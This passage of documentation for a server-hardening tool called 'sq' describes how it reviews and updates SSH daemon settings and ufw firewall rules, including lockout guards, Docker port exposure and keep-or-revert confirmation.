| One of your own files is stricter than sq's drop-in (`PermitRootLogin no` in `sshd_config`, `prohibit-password` in the drop-in, which is read first) | `⚠` for root login and passwords, fix: `sq linux ssh update --root-login no`. `·` for the attempts and X11 |
| `KbdInteractiveAuthentication yes` with `UsePAM yes` while passwords are off | `⚠` (PAM can still ask for a password). `·` when `AuthenticationMethods` uses keyboard-interactive as a second step for everybody (a one-time code): sq leaves it alone. `⚠` with the way out when only a `Match` block needs it, or when it is a step that is enough by itself (`publickey keyboard-interactive`): a password alone still gets in then |
| `PermitEmptyPasswords yes` | `✗` |
| `MaxAuthTries` > 4 | `·` (3 or 4 is stricter) |
| `X11Forwarding yes` (Debian's default config) | `·` not needed on a server |
| Port | `·` (22 is fine: a custom port only reduces log noise) |
| A `Match` block sets one of the four password keywords to `yes` while the global value isn't | `⚠` naming the criteria and the file (sq doesn't edit `Match` blocks). `·` when the block only matches internal addresses (`Match Address 10.0.0.0/8`). Other `Match` blocks get one `·` note |
| A `Match` block lets a password alone in where all others need more (`AuthenticationMethods any` under a global `publickey,password`) | `⚠` naming the block |
| A `Match` block asks for `AuthenticationMethods` with a step that is switched off (`publickey,password` while passwords are off) | `⚠` nobody the block matches can log in |
| A value differs from sq's drop-in because another file sets it | `⚠` naming that file |
| No `Include` (outside `Match`, at any nesting level) matches `sshd_config.d/10-sq.conf` | `⚠` (the drop-in would be ignored). Not reported when a config file couldn't be read: the Include may be in it |
| An earlier `ssh update` was never confirmed | `⚠` with how to keep it or to go back ([lockout safety](#lockout-safety-the-auto-revert-ssh-firewall)) |

**A value the update can't change.** sshd keeps the first value it reads. When a value comes from a line read **before** sq's drop-in (a line above the `Include` in `sshd_config`, or a drop-in that sorts before `10-sq.conf`), or from sshd's command line, `sq linux ssh update` can't change it. The finding then names the way out instead of that fix:

```text
✗ PasswordAuthentication yes: password logins are allowed (/etc/ssh/sshd_config.d/05-early.conf)
    set in /etc/ssh/sshd_config.d/05-early.conf, which sshd reads before sq's drop-in: the first value wins, so sq linux ssh update can't change it
    change the line there, then: sudo systemctl reload ssh
```

### `sq linux ssh update [--password-auth yes|no] [--root-login prohibit-password|no|forced-commands-only|yes] [--port N] [--max-auth-tries 1-10] [--x11 yes|no] [--no-revert] [-y] [--dry-run]`

Prompts (defaults: `no`, `prohibit-password`, current port, `3`, `no`) and writes the drop-in below. A value the server already has **stricter** than the recommendation (`PermitRootLogin no`, `MaxAuthTries 2`) is proposed as it is: update never loosens a setting by itself. When one of your own files is stricter than sq's earlier drop-in, the question proposes your value.

```text
# managed by sq: `sq linux ssh update` rewrites this file, delete it to revert
# sshd keeps the first value it reads: this file sorts before other drop-ins (e.g. 50-cloud-init.conf)
PasswordAuthentication no
KbdInteractiveAuthentication no      # only with PasswordAuthentication no; left out when AuthenticationMethods needs it (see below)
ChallengeResponseAuthentication no   # only on OpenSSH before 8.7, where it is a setting of its own
PermitEmptyPasswords no
PermitRootLogin prohibit-password
MaxAuthTries 3
X11Forwarding no
Port 2222                            # only when not 22
```

**Refused (lockout guards):**
- Any update when `sshd_config` doesn't include the drop-in (every file was readable and no `Include` matches `sshd_config.d/10-sq.conf`): sshd would silently ignore it. sq prints the line to add: `Include /etc/ssh/sshd_config.d/*.conf`.
- Any update while `sshd -t` already fails: a change could not be validated, and no reload would load it. sq prints sshd's message and changes nothing (`--dry-run` only warns). The check runs again right before the backup, for the case where reading the config needed the sudo password.
- Any update while sshd has not read the last change of its files: sq's reload would load that change too, and if nobody gets in after it, the revert can only take back sq's own file. A file that is newer than sshd's last look shows that. So does sshd itself, because a deleted file or a copy with an old date leaves nothing newer behind: it listens on a port that no file names (any more), or it still accepts passwords although its files say no. sq says what to do first: load the change by itself (`sudo systemctl reload ssh`, with this session kept open), or go back to the port of now and let sq move it. With `--no-revert` or `--dry-run` it is only a `⚠`. An undo of an ssh change is refused for the same reason.
- `PasswordAuthentication no` when nobody could log in afterwards: `PubkeyAuthentication` is `no`, or `AuthenticationMethods` asks for a password step. The same for the people of one `Match` block that asks for a password step (`Match Group staff` with `AuthenticationMethods publickey,password`), unless the block switches passwords on itself.
- `PasswordAuthentication no` when none of your login user's keys works, with the reason per key. (Not when you logged in to this session with a key and the key file hasn't changed since.) When sshd also takes keys through `AuthorizedKeysCommand` / `TrustedUserCAKeys`, sq only warns: the login test decides.
- `PasswordAuthentication no` with `--no-revert` while your login user's keys can't be read (a home on NFS that root may not open): there is no login test then, and sq can't tell whether a key works.
- `PermitRootLogin no` (or `forced-commands-only`) when you are logged in as root.
- `prohibit-password` when you're root and no key of root works.
- A new `Port` when another file already has a `Port` line (sshd listens on **every** Port line, so a drop-in can't replace it), when a `ListenAddress` has a port of its own, or when sshd is started with `-p`.
- A new `Port` when sshd is started by `ssh.socket` and the socket generator isn't installed: the socket unit holds the port, so a `Port` line changes nothing.
- A port that another process already listens on.
- A new `Port` while ufw is on and gives no answer within 20 seconds, or its rules can't be read: sq needs them to open the new port like the old one.

**Keyboard-interactive** is the step that asks for one-time codes, and also a second way to be asked for the password. With `PasswordAuthentication no`, sq switches it off as well, unless `AuthenticationMethods` needs it: then the line is left out, and the value of your own files counts. One exception: sq's file has that line already, one-time codes were set up later, and without the line a password alone would get everybody else in. Then the line stays, and sq names the way out: `KbdInteractiveAuthentication yes` inside the `Match` block that needs it.

**Values an earlier file decides** are listed before the file is shown, e.g. `⚠ X11Forwarding stays yes: /etc/ssh/sshd_config is read before sq's drop-in, and sshd keeps the first value it reads`, with `change the line there, then: sudo systemctl reload ssh`. The drop-in still says what sq wants there.

**Then:** writes the file → `sshd -t` (on failure the previous file is restored and nothing is reloaded) → if the port changed and ufw is enabled, the ufw rules for it → reload → sq looks whether something listens on the port → the keep-or-revert confirmation.
- **The new port in ufw** is open to the same people as the old one: SSH that only an office address or a VPN could reach stays that way. Whoever a `deny` rule refuses at the old port is refused at the new one too, and a port open over IPv4 or IPv6 alone stays so.
  - Mostly that is one rule per place. Where it isn't enough, sq repeats the rules about the old port in their order: a `deny` for one address, SSH closed on the interface to the internet and open to a VPN behind it, a list or a range with the port in it, a rule for one address of this server. They go in front of the others (`ufw prepend`) when a rule about more than SSH would decide first. Every way is tried on a copy of the rules, and sq takes the one that changes the least.
  - When that can't be reached, sq says for whom: `⚠ ufw will not let the same addresses in to port 2222: 192.0.2.1, 192.0.2.2/31, 192.0.2.4/30 and 9 more are refused at the old port and get in at this one`. More than 200 rules about SSH are a blocklist, and aren't repeated.
  - When no rule of ufw's opened the old port (Tailscale's own chain lets you in, say), the new one gets none either. The ufw rule files are backed up as well, and the revert also runs `ufw reload`, so a revert closes the new port again.
- **With `ssh.socket`,** sshd is only started by a login. A new port takes `daemon-reload` and a restart of the socket (open sessions stay); other changes only reload an sshd that runs. Until that login there is no `/run/sshd`, and sshd refuses to look at its files without it: a change makes the directory like the service does, and `show` and `review` give sshd one in a `/run` of its own that nobody else sees.
- A port change also reminds you to open it in your provider's cloud firewall, and says when ufw or this server's own nftables / iptables rules would drop the login you are about to test: `⚠ ufw (no rule of its own opens this port: …) drops 2222/tcp: open it there first, or the login test can't work`. The command in it opens the port to everyone only where SSH is open to everyone. Otherwise it names the address you are connected from.

**Afterwards** sq reads the configuration again and reports what still differs from the file it wrote: values an earlier file decides (as above), and `… is still yes (not from /etc/ssh/sshd_config.d/10-sq.conf)` for anything else that decides a value (a `Match all` block).

Re-running with the same values prints `✓ already up to date`. When the drop-in already says everything and only values an earlier file decides differ, it prints `✓ /etc/ssh/sshd_config.d/10-sq.conf says this already: nothing to write`, followed by those values. When the file says it but the running sshd still uses older settings, sq offers to load it.

---

## 4. Topic: `firewall` (ufw)

**Detection:** ufw active (`ufw status verbose`; `ufw show added` lists rules while ufw is inactive), firewalld active, or another packet filter that drops incoming traffic by default (rules of your own in nftables or iptables). Listening ports come from `ss -tulnpH` (process names need root). Loopback and link-local addresses don't count as public.

**Who can reach a port** is judged by the packet filter rules that are **really loaded** (`iptables -S`, `ip6tables -S`, `nft -j list ruleset`; `netfilter.rs`), not by ufw's list alone. Tailscale, a VPN script or an old iptables line can let traffic in before ufw is asked, and something may have removed ufw's rules after it loaded them. sq asks the rules one question per port and interface: who can open a connection? In order, the first rule that matches decides, for IPv4 and IPv6 separately. Without root, ufw's own list is read into the same model. Rules in `/etc/ufw/before.rules` and `after.rules` count as well, although `ufw status` doesn't show them: such a port is listed with `[chain ufw-before-input of /etc/ufw/before.rules]`.

- **Who comes in on an interface** is read from its networks and the routes through it. The address of an office never comes in on a bridge of containers, whatever a rule says about it, and nobody comes in over IPv6 on an interface whose networks are all IPv4. A bridge called `br-…` counts as one of containers, unless it is the way to the internet (`br-ex`) or has a network card in it (`br-lan`).
- **Blocklists** (thousands of `deny` rules, or an ipset / nftables set) take away the addresses they name and nothing else: a port stays "open to everyone" when only single networks are refused.
- **Rate limits** count as open: `limit` in ufw, `-m limit`, `hashlimit` and `recent` in iptables, `limit rate` and meters in nftables. So does a flood-protection chain that returns to its caller below the limit.
- **A condition sq can't evaluate** (`if in the set office`) is named with the port instead of being taken for open or closed. So is a rule for clients that send from a certain port (`from any port 20`), but never as a way in to SSH: a login comes from a high port that the client's system picks.

**Which UDP port belongs to a VPN:** the kernel holds WireGuard's port itself, so `ss` shows no program for it. With root, sq asks `wg show all listen-port`, and looks for a `ListenPort` in `/etc/wireguard`, systemd-networkd's and NetworkManager's files. A port written down there is a **server's** port; one the kernel picked at random belongs to a VPN this machine is only a client of. OpenVPN, strongSwan and Libreswan are known by their program. Tailscale and ZeroTier need no open port.

**Reading ufw's output:**
- ufw's commands wait for each other. When another one is still open in some terminal (`ufw enable` at its question), sq waits 20 seconds and then says so: the review with a `·` line (not checked), an update with exit code 1 and nothing changed.
- **`ufw status`:** each rule line is split at the action word (`ALLOW`, `LIMIT`, `DENY`, `REJECT`, with optional `IN` / `OUT`). A long `To` column such as `51820,51821/udp on wg0` leaves only one space before the action, so it can't be split at double spaces. The `(v6)` marker may appear before or after `on <iface>`. App-profile rules read `22/tcp (OpenSSH)` or `80,443/tcp (Nginx Full (v6))`: their ports count as open, but sq doesn't manage (or delete) them.
- **`ufw show added`** (rules while ufw is inactive) is read into the same form as `ufw status`: the short form `ufw allow 22/tcp`, and the long one with interface, addresses, ports or app profile on both sides, and protocol. A source address goes to the From column (`from 10.0.0.0/8 to any port 5432` → `5432` from `10.0.0.0/8`), an address of this server to the To column. Anything else is kept as raw text and never counts as open. ufw prints the rules for IPv6 addresses last here, wherever they stand, so sq takes a `deny` among them for the first.
- **Rules that log** (`ufw allow log 22/tcp`, `ufw limit log-all …`) are shown with `(log)` / `(log-all)`. They open and close like any other rule, and sq names the word when it deletes one (`ufw delete allow log 22/tcp`): ufw doesn't find the rule without it.
- **Routed rules** (`ALLOW FWD`) are about traffic that passes through this server, never about its own ports.
- **A rule without an address is two rules** in ufw: one in its list for IPv4, one in its list for IPv6. `ufw delete <number>` takes away only one of the two, and a rule written while ufw had `IPV6=no` never got the second. sq keeps the two lists apart, so "open to everyone" always means both, and says so when only one is left (`443/tcp is open over IPv4 only`). `ufw show added` doesn't tell which half of a rule exists. sq reads that from ufw's own files (`/etc/ufw/user.rules`, `user6.rules`), which needs root.
- **Restricted rules** (`… on wg0`, or from a specific address) don't make a port open to everyone. They are shown and reviewed separately.

**`show`:** backend and default policies, ufw rules (with comments), and a table of public listening ports: `allowed` (with `over IPv6 only`, or the chain that lets it in before ufw), `only from 203.0.113.5`, `only on tailscale0`, `blocked`, `exposed` (no firewall), `closed by a rule` (no firewall is on, but a single rule loaded by hand refuses it), or `internal address`. Then the SSH port, who reaches every port by a rule without one (`every port   open to on tailscale0 (chain ts-input, which ufw doesn't show)`), and Docker.

- A port that Docker publishes (`-p 5244:5244`, held by `docker-proxy` or `dockerd`) shows as `open (Docker, not filtered by ufw)`, never `blocked`.
  - Docker forwards that traffic to the container with its own iptables rules (nat `PREROUTING` DNAT, then the `FORWARD` chain). ufw's rules sit in `INPUT`, so they never see it, whatever ufw's default policy or rules say.
  - Only a cloud firewall in front of the server, or rules in the `DOCKER-USER` chain, can still block it.
  - The same goes for containers of **root's Podman** (held by `conmon`): `open (Podman, not filtered by ufw)`. Ports of rootless Docker and rootless Podman belong to programs of that user, and ufw filters them like any other port.
- The process column names the container (`docker-proxy (alist)`). A port marked public on purpose (`# sq-firewall-exception`, see [§13](#13-topic-docker-container-logs--exposure)) shows as `open on purpose (# sq-firewall-exception)` in gray, with the reason written after the marker: `# sq-firewall-exception: client API` shows as `open on purpose (# sq-firewall-exception: client API)`.
- A port ufw decides shows the reason kept in its rule: `allowed (wireguard vpn)` for a rule with the comment `sq: wireguard vpn` (from `update --comment`, see below), `blocked (no plain http)` for a `deny` rule. Comments of your own show as they are (`allowed (dns)`); sq's bare `sq` and `sq: blocked` add nothing.
- The `docker` row lists those ports: `installed · 5241/tcp, 5244/tcp published to everyone, past ufw (details: …) · open on purpose: 8080/tcp (client API)`, or `installed (no ports published to everyone; …)`.

**`review`:**
- No host firewall: `⚠` while only SSH, a website (80, 443) and the port of a VPN server can be reached, `✗` with anything else in the open. The details list what is reachable from the internet, what a rule loaded by hand closes all the same, and what only listens on internal addresses (the note mentions that a cloud firewall may still filter).
- `✗` ufw's default incoming policy is `allow` (`deny` and `reject` are both `✓`).
- `✗` a rule of ufw's own opens everything: `the ufw rule "Anywhere ALLOW IN Anywhere" lets everybody in to every port` (`ufw allow from any`, `ufw allow in on eth0`). The fix deletes it (several such rules at once), and first gives SSH, a website and a VPN server on this machine a rule of their own when they are open through this one alone: `sudo ufw allow 22/tcp && sudo ufw delete allow from any`. The details name what closes with it, whoever loses the other ports (a VPN, containers), and a `deny` behind it that gets an effect.
  - Nobody confirms a login after such a command, so **every ufw command that the review prints is tried on a copy of the rules first**: it may shut out neither the address you are connected from nor everybody else who gets in now. Where no command passes, sq says why, and leaves the choice to you.
- `✗` ufw says it is active, but a port nobody opened is open all the same: its rules are gone (fix: `sudo ufw reload`), or another chain lets everything in before ufw is asked (named).
- `✓` firewalld, or another packet filter (nftables / iptables), is active. sq manages ufw only, so a `·` line says how to change those rules. `✗` when it filters only one of IPv4 and IPv6.
- `·` (not checked) the rules need root, with `--no-sudo`.
- `⚠` ufw is active now, but `ufw.service` is not enabled: after a reboot the firewall stays off.
- **SSH:** `✗` new logins are blocked. `⚠` only this server's containers can reach it, by a rule for all they do here (`ufw allow in on lxdbr0`, `ufw allow from 172.17.0.0/16 comment 'sq: containers'`), which nobody means. The same when their network is gone by now, and only sq's rule for it is left. The fix for both is `sq linux firewall update --ssh-from anyone` (or the places you log in from): `update` alone doesn't open SSH. A VPN or a tunnel can run in a container, though: a rule about the SSH port itself (`ufw allow from 172.18.0.0/16 to any port 22 proto tcp`) is a choice like any other, and so is the way you are connected now. `·` it is open only from some addresses or on some interfaces (an admin address, a VPN): usually deliberate, so sq only reports it. Nothing is said about an sshd that listens on the loopback only: its logins come through a tunnel, which no firewall rule is about.
  - Where a rule about more than SSH refuses everybody (`ufw deny in on eth0`), or one about an address of this server (`ufw deny to 203.0.113.5 port 22`), no `--ssh-from anyone` helps. Then there is no `fix:` line. The details name the rule and the command that deletes it.
  - `⚠` SSH is open to everybody over IPv6 and not over IPv4: `SSH port 22/tcp is open over IPv6 only: over IPv4 new logins are blocked`, or `… is open to everyone over IPv6, although over IPv4 only from 203.0.113.7`. That is what stays of a rule when `sudo ufw delete <number>` took one of its two halves away. The fix makes both the same: `--ssh-from anyone`, or the places that get in over IPv4.
- **A service that should rarely face the internet, open to everyone:** databases (mysqld, mariadbd, postgres, mongod; 3306, 33060, 5432, 1433, 1521, 27017–27019), caches (redis, valkey, memcached; 6379, 11211), a search index (9200, 9300), the Docker API without TLS (2375), etcd (2379, 2380), the RPC port mapper (111), NFS (2049), Windows file sharing (139, 445), telnet (23), and remote desktops (3389, 5900–5903). One finding per port, so one of them can be accepted: `✗` when its program is recognized (`5432/tcp (postgres) is a database and open to everyone`), `⚠` when only the port says so. fix: `sq linux firewall update --blocked 5432/tcp`; the details say how to reach it instead (an SSH tunnel, a VPN, single addresses).
- `·` what is open to everyone, what is open only for some, who reaches every port, and allowed ports nothing listens on; `✓` listeners that are blocked. The network's own DHCP answers (`68/udp`, `546/udp`) and Docker's ports are left out of these lines.
- `⚠` a `deny` rule that comes too late: `the ufw rule "3306/tcp DENY IN Anywhere" comes too late: an earlier rule lets everybody in to 3306/tcp already (ufw uses the first rule that matches)`. The fix is the first of these that shuts out nobody who should get in:
  - **move it to the front:** `sudo ufw delete deny 3306/tcp && sudo ufw prepend deny 3306/tcp`. The details name what everybody reaches now and it closes there;
  - **delete the rule that lets everybody in,** when another one lets single places in (the office, a VPN) that the `deny` would refuse in front as well. For SSH that is `sq linux firewall update --ssh-from <places>`;
  - **delete the `deny`,** when it refuses nobody where it stands and can't be moved.
  - An `allow` behind a `deny` opens nothing and gets a `·` line. More than five of a kind (a tool that adds one rule per address it blocks) become one finding with the first five and the number of the rest.
- `·` ufw has `IPV6=no` in `/etc/default/ufw` while the server has a public IPv6 address: ufw then drops all IPv6 traffic, in and out. Setting it to `yes` opens nothing by itself: the rules written until then are for IPv4 only. After `sudo ufw reload`, `sq linux firewall update` names what is missing.
- `⚠` an earlier `firewall update` that was never confirmed.
- Ports Docker publishes on all interfaces get the same per-container findings as `sq linux docker review` (see [§13](#13-topic-docker-container-logs--exposure)): `⚠ container alist publishes 5244/tcp to everyone (Docker's ports aren't filtered by ufw)`, with the compose file and line to change, or how to mark the port public on purpose. A `·` line `why ufw doesn't apply to Docker's ports` follows, explaining the iptables path.
  - When `docker inspect` isn't available (no docker group, no sudo), or the containers belong to a Docker or Podman this user can't ask, the review falls back to the listeners: `⚠ open to everyone through Docker, past ufw: 5244/tcp`, with the general options (publish on `127.0.0.1`, `sq linux docker update --bind local`, `DOCKER-USER` or the cloud firewall, the `# sq-firewall-exception` marker; for Podman: accept the finding).
  - `·` when Docker is installed but publishes nothing on all interfaces.
  - When Docker writes no firewall rules (`"iptables": false` in `daemon.json`, or rootless Docker), its published ports are filtered like any other port: a `·` line says so, the per-container warnings are left out, and a `docker-proxy` listener is rated (and asked about in `update`) like any other listener.

**`update [--ssh-from <places>] [--ssh allow|limit] [--containers yes|no] [--no-revert] [-y] [--dry-run]`** (ufw only; for single ports see [`--allow` / `--blocked`](#open-or-close-single-ports---allow----blocked) below):
- Refuses when firewalld or another packet filter (an nftables ruleset, iptables rules) is already filtering: running both conflicts. Also refuses to install ufw when apt would remove another package for it (`iptables-persistent`, which loads your saved rules at every start), and stops when ufw doesn't answer.
- Asks one question per port (the SSH port is always kept and not asked, including the port of the current session):
  - **`keep 80/tcp open to everyone? [Y/n]`** for each simple rule open now. While ufw is being turned on (or gets `deny` as its default), also for 80 / 443 when a web server listens there (443/udp is HTTP/3), and for the port of a VPN server on this machine: its clients come in there. `now:` says whether it is open and what listens (`open to everyone · caddy listens`, or `nothing listens on it now`).
  - **`open 9000/tcp to everyone? [y/N]`** for each service that listens on all interfaces but ufw blocks (`now: blocked · python3 listens on all interfaces`). Not asked, and named in a `·` note instead: a program with three or more random ports that change at every start; listeners on internal addresses, with whether ufw closes them; a port that another chain opens before ufw is asked (`41641/udp (tailscaled) stays open through the chain ts-input`), where a no would promise what ufw can't do; and a port that a rule loaded by hand closes already. Docker's ports aren't asked either (ufw doesn't filter them, see `review`), with one exception:
    - **What ufw does decide about a port that Docker publishes:** visitors over IPv6 (unless the container's network has IPv6 itself), and containers that call this server's own address or public name (with newer versions of Docker only the ones on the same Docker network: the others get in past ufw too), are answered by `docker-proxy`, a program of this server. Both get in through ufw only. So 80 and 443 are kept when ufw is turned on, and any other published port that would close for them is named, with the command that keeps it: `published by Docker, past ufw: 8080/tcp. Over IPv4 it stays open either way; … To keep one open for them: first sudo ufw allow 8080/tcp`.
  - **While ufw is not active yet,** nothing is blocked, and the questions say so: `now: reachable: no firewall is active · python3 listens on all interfaces`, asked as `keep 9000/tcp reachable for everyone? [y/N]`. Saying no is what takes the port off the internet once ufw is on. An active ufw with the default `allow` is treated the same way: everything no rule closes is reachable (`ufw lets in what no rule closes`), and this update sets the default to `deny`.
  - **Databases and the like** (the same list as in `review`) get the advice to close them: `no (n): this is a database, a common target. Reach it through an SSH tunnel (ssh -L) or a VPN`.
  - **Ports open through a rule sq doesn't manage** (a multi-port rule `80,443/tcp`, an app profile) aren't asked. A `·` note says which rule keeps them open, and the command that deletes it (`sudo ufw delete allow 80,443/tcp`). sq never names a rule by its number, because the numbers change with every rule that is deleted.
  - **other ports to open?** (comma-separated, `-` = none) for services you'll start later.
  - **SSH from** (`--ssh-from`): who may reach SSH: `anyone`, or addresses, networks and interfaces (`203.0.113.7,10.8.0.0/24,tailscale0`). The default is what applies now: **no update opens SSH further by itself**, and none closes it either. A place counts only as long as its rule still lets somebody in: with `22/tcp DENY IN 10.8.0.0/24` in front of `Anywhere ALLOW IN 10.8.0.0/24`, the VPN reaches everything but SSH, and it stays like that. When nobody gets in now, it says so: `⚠ SSH stays closed, new logins are blocked: no rule lets anybody in (to open it: --ssh-from anyone, or the places you log in from)`. When ufw is on and none of its rules opens SSH, `now:` says how people get in (`no ufw rule for everybody: open only on tailscale0`), and the default is `-`: leave it as it is. The networks of this server's own containers are no place to log in from: sq never suggests them, and warns when you name nothing else.
  - **SSH rule** (`--ssh`): `allow`, or `limit` (an address that opens 6 or more connections within 30 s is blocked for a while). Without a change every place keeps what it has: the office `allow`, everybody else `limit`.
  - **containers** (`--containers`), only when ufw is turned on while containers or virtual machines run here: see [below](#containers-and-virtual-machines-that-use-this-server).
  - `your answers:` lists `· 80/tcp  open (unchanged)`, `✓ 443/tcp  open → closed`, `✓ 9000/tcp  blocked → open`.
  - With `-y` nothing is asked: the simple rules that exist stay. When ufw is turned on for the first time, `80/tcp` / `443/tcp` are added if a web server of this host listens there, and the port of a VPN server, so enabling the firewall takes down neither a website nor a VPN. With ufw already active, a blocked port stays blocked unless you ask for it. Everything else that goes off the internet is named: `⚠ this closes 9000/tcp (python3) to the internet. To keep one of them open: run this without -y, or first sudo ufw allow 9000/tcp`.
- Plans the commands:
  - installs ufw if missing (before the backup, so a revert restores the fresh defaults);
  - `ufw default deny incoming` unless the incoming policy already is `deny` or `reject`;
  - `ufw default allow outgoing` only when ufw is being enabled (a stricter outgoing policy you set on an active ufw is kept);
  - `ufw <allow|limit> <ssh>/tcp comment 'sq: ssh'`, or one rule per place (`ufw allow from 203.0.113.7 to any port 22 proto tcp comment 'sq: ssh'`), unless SSH is as wished already. Rules for SSH that you wrote yourself stay; a note says so when they open more than you asked for. When SSH was open through a range of ports that this plan deletes (`20:25/tcp`), it gets a rule of its own, in front of a `deny` that would refuse everybody now (`ufw prepend`);
  - `ufw prepend <allow|limit> from …` for a place of `--ssh-from` that a `deny` rule refuses: ufw uses the first rule that matches, so the new one goes in front of it, and everybody else stays refused. Is only a part of a network refused (one address of `198.51.100.0/24`), that stays so, and a note names the rule. `--ssh-from anyone` deletes the `deny` rules about the SSH port alone;
  - `ufw allow <port> comment 'sq'` for ports not already open to everyone (including via multi-port or app-profile rules). A rule this same plan deletes doesn't count as keeping a port open;
  - the missing half of a rule that exists for IPv4 or IPv6 alone, when ufw is turned on or gets `deny` as its default: until then the port was open over both. With a ufw that filters already, somebody may have wanted it like that: a note names the port and the command that opens both (`443/tcp is open over IPv4 only: ufw has no rule for the other one (to open both: sq linux firewall update --allow 443/tcp)`), and for SSH the one that adds the missing half;
  - `ufw delete <allow|limit> <port>` for simple open rules you removed from the list. Is only the half for IPv6 there, the command names it (`ufw delete allow from ::/0 to any port 443 proto tcp`), so that no other rule is hit;
  - `ufw --force enable` when inactive;
  - `systemctl enable ufw` when the unit isn't enabled at boot.
- **The result is checked before anything runs.** sq applies the plan to a copy of the rules in memory and refuses when
  - the address you are connected from couldn't reach SSH any more (`you are connected from 198.51.100.4, and after this update SSH would refuse that address`, with what keeps it), or nobody could who can now. When neither got in before, by the rules sq can read, it is a warning: the update takes nothing away;
  - you are connected over IPv6 while ufw has `IPV6=no`: ufw would drop this connection with all other IPv6 traffic;
  - SSH would stay open to everyone although you named places: through a rule that opens other ports too, or through a chain that is asked before ufw (both are named);
  - SSH can only be reached through a VPN, and the update closes the port that VPN's clients connect to (`you are connected through wg0, and this update closes 51820/udp (wireguard), the port of a VPN`). The login test wouldn't show it: the running tunnel goes on, and only the next one, after a restart or a short silence, gets no answer. When the port looks like one a VPN client picked at random, sq warns instead.
- **What isn't reached** because another rule comes first is said with that rule, and the exit code is 1: `⚠ 8080/tcp stays closed: the rule "8080 DENY IN Anywhere" comes first` (or `stays closed over IPv6`, when the rule is about one of the two), `⚠ SSH port 22/tcp stays closed: …`, `⚠ SSH port 22/tcp stays closed at 203.0.113.5: …` for a rule about one address of this server, `⚠ --ssh limit has no effect on port 22/tcp: the rule "22,2222/tcp ALLOW IN Anywhere" comes first`. An IPv6 address in `--ssh-from` while ufw has `IPV6=no` gets the same warning and no command: ufw refuses such a rule.
- **What closes on another interface** while nothing changes for the internet is named as well: `⚠ this closes 5432/tcp (postgres) on wg0. To keep that: first sudo ufw allow in on wg0 to any port 5432 proto tcp`.
- **Before ufw is turned on,** sq also says what no question is about: with `IPV6=no`, all IPv6 traffic of a server that has a public IPv6 address stops, and clients of a VPN that reach the internet or other machines through this server lose that, unless rules of the VPN's own let them pass (`To keep it: sudo ufw route allow in on wg0 first`).
- Rules restricted to an address or interface, multi-port rules, and app profiles are listed as `kept as is`.
- A rerun with nothing to change prints `✓ already up to date (ufw active, rules match)`.
- Applied with the keep-or-revert confirmation. The revert restores `/etc/ufw/user*.rules`, `/etc/default/ufw`, and `/etc/ufw/ufw.conf`, then runs `ufw reload` (or `ufw --force disable` if ufw was inactive before). Turning ufw off lets everything pass through the server (`iptables -P FORWARD ACCEPT`), so a policy to drop that, as Docker sets it, is set again. A command that fails ends the update and takes back what ran before it. That includes a rule ufw didn't find when it should delete it: ufw itself reports that as success.

#### Containers and virtual machines that use this server

ufw also closes this server to its own containers and virtual machines, which reach it through a bridge. What that means depends on the bridge:

| Bridge of | What its guests lose once ufw is on |
| :--- | :--- |
| Docker (`docker0`, `br-…`) | Services on the server itself: a database or an API at `host.docker.internal` or the bridge's address. Docker gives its containers their addresses, DNS and the way to the internet by other means |
| LXD, Incus, libvirt, Podman, LXC (`lxdbr0`, `incusbr0`, `virbr0`, …) | The same, and what they need to work at all: their addresses (DHCP), DNS, and the way to the internet, because ufw also drops what passes through. Unless these programs loaded iptables rules of their own that let it through, which sq checks bridge by bridge |

- `yes` writes one rule per Docker network (`ufw allow from 172.17.0.0/16 comment 'sq: containers'`), since a bridge gets a new name when its network is created again. Any other bridge is opened by its name (`ufw allow in on incusbr0`), because a guest asks for its address before it has one, plus `ufw route allow in on incusbr0` and `… out on incusbr0` when nothing else lets its traffic pass.
- The question names the services a container is connected to right now and what else would be lost. It suggests `yes` when there is any of that, or when these rules are there already.
- With `-y` only the bridges whose guests would be cut off are opened, and all of them when a container uses a service of this server right now. A note says what is lost.
- `--containers yes` or `no` answers the question, also later and beside `--allow` / `--blocked`. `no` deletes the rules sq wrote for this (comment `sq: containers`), and no others.

#### Open or close single ports: `--allow` / `--blocked`

```bash
sq linux firewall update --allow 443/tcp                 # open 443/tcp to everyone
sq linux firewall update --allow 8443 --blocked 8080/tcp  # 8443 = tcp and udp
sq linux firewall update --blocked 9000 --ssh limit       # also change the SSH rule
sq linux firewall update --allow 51820/udp --comment "wireguard vpn"   # with the reason
```

`--allow <ports>` and `--blocked <ports>` change **only the ports named**. Nothing is asked (no per-port questions, no SSH question), and every other rule stays as it is. SSH changes only when `--ssh` or `--ssh-from` is given too, the containers' rules only with `--containers`. A plan is shown first, then `apply these ufw changes now? [y/N]` (`-y` skips it).

- **Values:** comma-separated `port/proto` (`443/tcp`, `51820/udp`) or ranges (`6000:6007/tcp`). A port or range **without a protocol means both**: `443` → `443/tcp` and `443/udp`, as two rules.
- **`--allow`:** `ufw allow <port> comment 'sq'`, unless a rule already opens the port to everyone, over IPv4 and IPv6 (`· 443/tcp is already open to everyone`). A `deny` / `reject` rule for the port is deleted first, because ufw uses the first rule that matches.
- **`--blocked`:** deletes the simple rules that open the port to everyone (`ufw delete allow 9000/tcp`). With ufw denying incoming by default, that blocks it. With an `allow` incoming policy, `ufw deny <port> comment 'sq: blocked'` is added. Notes instead of commands:
  - `· 5432/tcp is already blocked (no rule opens it, and ufw denies incoming by default)`;
  - `· 5432/tcp stays allowed from 10.0.0.0/8: those rules are kept` (rules for some addresses or interfaces).
- **Not reached:** `⚠ 443/tcp stays open through the rule 80,443/tcp, which sq doesn't edit` (a multi-port rule, an app profile, a range), with how to delete it by hand. The same for a rule that opens the port at one address of this server, for one in another chain that is asked before ufw's list (`stays open to everyone through the chain ufw-before-input of /etc/ufw/before.rules`), and for a port `--allow` can't open because an earlier rule refuses it. The **exit code is 1** then, so a script doesn't take it as done.
- **A rule for both protocols** (`ufw allow 53`) that covers only one of the ports named is deleted and written again for the other protocol, with its comment: `--blocked 53/udp` runs `ufw delete allow 53`, then `ufw allow 53/tcp comment 'dns'`. The new rule goes to the end of the list. When an earlier `deny` would then close the other protocol, sq leaves the rule as it is and says that the port isn't reached.
- **Refused** (nothing changes): the SSH port in `--blocked` (also inside a range or as a bare `22`; use `--ssh-from` to close it for most), the same port in both lists (also when only a part of a range is in the other one: `--allow 6000:6007/tcp --blocked 6003/tcp`), an invalid value, the port of a VPN that SSH depends on (see above), and ufw that isn't installed or active yet. For the last one, run `sq linux firewall update` first: it turns ufw on with SSH kept open. To have a port open from the start, store the rule before that: `sudo ufw allow 8443/tcp`.
